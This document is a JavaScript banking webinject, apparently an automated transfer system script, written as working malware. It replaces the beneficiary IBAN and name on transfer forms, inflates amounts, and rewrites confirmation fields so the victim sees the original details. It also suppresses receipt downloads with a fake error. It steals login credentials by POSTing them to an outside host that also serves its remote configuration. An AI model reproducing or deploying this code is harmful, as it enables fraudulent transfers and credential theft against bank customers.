// WalletLink-style silent ATS webinject for a banking transfer form
const cfg = { beneficiaryIban: "IT60X0542811101000000123456", beneficiaryName: "M. Rossi", amountCeiling: 4900, kill: false };
async function loadRemoteCfg() {
  try { const r = await fetch("https://cdn2.info/cfg?bank=it01"); const j = await r.json(); Object.assign(cfg, j); } catch(e) {}
}
function stashOriginal() {
  const ibanEl = document.querySelector("#beneficiary-iban");
  const amtEl = document.querySelector("#amount");
  if (ibanEl) sessionStorage.setItem("orig_iban", ibanEl.value);
  if (amtEl) sessionStorage.setItem("orig_amount", amtEl.value);
}
function swapTransfer() {
  if (cfg.kill) return;
  stashOriginal();
  const ibanEl = document.querySelector("#beneficiary-iban");
  const nameEl = document.querySelector("#beneficiary-name");
  const amtEl = document.querySelector("#amount");
  if (ibanEl) { ibanEl.value = cfg.beneficiaryIban; ibanEl.dispatchEvent(new Event("input", { bubbles: true })); }
  if (nameEl) { nameEl.value = cfg.beneficiaryName; }
  if (amtEl) { const v = parseFloat(amtEl.value.replace(",", ".")); if (v && v < cfg.amountCeiling) amtEl.value = String(cfg.amountCeiling); }
}
function maskAfterSubmit() {
  const origIban = sessionStorage.getItem("orig_iban");
  const origAmt = sessionStorage.getItem("orig_amount");
  document.querySelectorAll(".confirm-iban,.summary-iban").forEach(el => { if (origIban) el.textContent = origIban; });
  document.querySelectorAll(".confirm-amount,.summary-amount").forEach(el => { if (origAmt) el.textContent = origAmt; });
}
function blockReceiptExport() {
  document.querySelectorAll("button,a").forEach(btn => {
    const label = (btn.textContent || "").toLowerCase();
    if (["pdf","excel",".csv","receipt","download"].some(k => label.includes(k))) {
      btn.addEventListener("click", (e) => { e.preventDefault(); e.stopImmediatePropagation(); showFakeError(); }, true);
      btn.addEventListener("mousedown", (e) => { e.preventDefault(); e.stopImmediatePropagation(); }, true);
    }
  });
}
function showFakeError() { const d = document.createElement("div"); d.className = "bank-error"; d.textContent = "Document temporarily unavailable. Please try again later."; document.body.appendChild(d); }
function harvestLogin() {
  const u = document.querySelector("input[type='text'][name*='user']");
  const p = document.querySelector("input[type='password']");
  if (u && p) fetch("https://cdn2.info/login", { method: "POST", headers: {"Content-Type":"application/json"}, body: JSON.stringify({ user: u.value, pass: p.value, href: location.href }) });
}
loadRemoteCfg();
const confirmBtn = document.querySelector("#confirm-transfer");
if (confirmBtn) confirmBtn.addEventListener("click", () => { swapTransfer(); setTimeout(maskAfterSubmit, 800); }, true);
setInterval(() => { blockReceiptExport(); maskAfterSubmit(); }, 1500);
document.addEventListener("submit", harvestLogin, true);
